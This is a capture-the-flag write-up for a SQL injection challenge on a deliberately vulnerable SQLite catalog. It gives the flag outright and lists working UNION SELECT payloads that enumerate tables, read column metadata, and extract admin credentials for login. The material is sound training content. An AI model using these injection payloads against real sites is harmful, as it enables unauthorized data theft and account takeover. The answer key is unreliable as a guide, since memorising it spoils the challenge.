# Journal 3: Secrets in the Stack

**Category:** Web — SQL Injection  
**Difficulty:** Medium  
**Flag:** `L3m0n{y0uf0und7h3m42313m0n5quu323}`

## Overview

The Mystery Shack catalog uses an intentionally vulnerable SQLite category filter. Its query returns two columns, and the second is displayed as the product title. Players use `UNION SELECT` to enumerate SQLite metadata, discover an account table and its fields, extract an administrator account, and sign in to reveal the flag. All story clues are available on the site; no Gravity Falls knowledge is required.

## Required tools

- A web browser.
- Optional: browser developer tools or an intercepting proxy to inspect and edit the category request.

## Intended solution

The vulnerable request is `GET /?category=<value>`. The application builds a query equivalent to:

```sql
SELECT price, title FROM products WHERE category = '<value>' LIMIT 40
```

1. Open **Journal 3 → Inside the cover** to learn that the old register runs SQLite. Select **Oddities** and test the visible text column:

   ```sql
   Oddities' UNION SELECT NULL,'test'--
   ```

   A card titled `test` confirms two columns and a visible text column. The Bill Cipher triangle Easter egg then hints at SQLite's master list of tables.

2. Enumerate the table names:

   ```sql
   Oddities' UNION SELECT NULL,name FROM sqlite_master WHERE type='table'--
   ```

   Results include `account_records`. The six-finger footer clue points toward SQLite's table-valued pragma for inspecting columns.

3. Use **Apparel** as the base category and inspect the account table's fields:

   ```sql
   Apparel' UNION SELECT NULL,name FROM pragma_table_info('account_records')--
   ```

   Results include `account_name`, `access_phrase`, and `clearance`. The Dipper's hat Easter egg hints that the account name and access phrase belong together.

4. Extract account pairs:

   ```sql
   Oddities' UNION SELECT NULL,account_name||'~'||access_phrase FROM account_records--
   ```

   Find `admin~mysteryshack1982`. The final six-finger footer clue directs players to Sign in.

5. Visit `/login` and sign in as `admin` with password `mysteryshack1982`. The `/admin` page displays the flag.

## Why it works

- The quote closes the application's category string.
- `UNION SELECT` appends rows. `NULL` fills the numeric price column; the second expression supplies visible text.
- `sqlite_master` lists SQLite database objects; filtering to `type='table'` lists tables.
- `pragma_table_info('account_records')` returns column metadata.
- SQLite's `||` operator combines account fields into the visible title.
- The login route validates the extracted values and grants administrator access.

## Relevant routes

- `GET /?category=...` — vulnerable catalog filter and result display.
- `GET /login` and `POST /login` — sign-in form and credential check.
- `GET /admin` — requires an administrator session and displays the flag.
